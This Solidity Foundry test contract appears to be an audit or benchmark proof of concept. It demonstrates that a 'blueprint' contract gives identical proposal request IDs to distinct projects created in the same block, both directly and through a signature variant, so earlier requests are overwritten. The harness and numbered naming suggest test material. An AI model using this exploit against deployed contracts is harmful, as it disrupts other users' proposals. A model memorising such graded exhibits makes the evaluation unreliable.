// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L15_r2 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    uint256 constant PK = 0xA11CE;
    string constant REC = "eyJ0eXBlIjoiREEifQ==";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        _directCollision();
        _sigCollision();
    }

    // Two distinct projects, same recParam, same block -> identical proposal requestID
    function _directCollision() private {
        bytes32 pid1 = keccak256("proposal-pid-1");
        bytes32 pid2 = keccak256("proposal-pid-2");

        vm.startPrank(USER);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, REC, "https://solver-a.example");
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, REC, "https://solver-b.example");
        vm.stopPrank();

        assertTrue(req1 != bytes32(0), "requestID must be non-zero");
        assertEq(req1, req2, "proposal request IDs collide across distinct projects");

        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, req1, "project 1 stores colliding request ID");
        assertEq(stored2, req2, "project 2 stores colliding request ID");
        assertEq(stored1, stored2, "distinct projects share one requestID -> first request lost");

        assertEq(blueprint.getLatestProposalRequestID(USER), req2, "latest proposal request overwritten");
    }

    // Same collision through the WithSig variant
    function _sigCollision() private {
        address signer = vm.addr(PK);
        bytes32 pid3 = keccak256("proposal-pid-3");
        bytes32 pid4 = keccak256("proposal-pid-4");
        string memory url3 = "https://solver-c.example";
        string memory url4 = "https://solver-d.example";

        bytes memory sig3 = _signProposal(pid3, url3);
        bytes memory sig4 = _signProposal(pid4, url4);

        bytes32 req3 = blueprint.createProjectIDAndProposalRequestWithSig(pid3, REC, url3, sig3);
        bytes32 req4 = blueprint.createProjectIDAndProposalRequestWithSig(pid4, REC, url4, sig4);

        assertEq(req3, req4, "WithSig proposal request IDs collide across distinct projects");
        assertEq(blueprint.getLatestProposalRequestID(signer), req4, "latest proposal request overwritten (sig)");
    }

    function _signProposal(bytes32 pid, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, REC, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
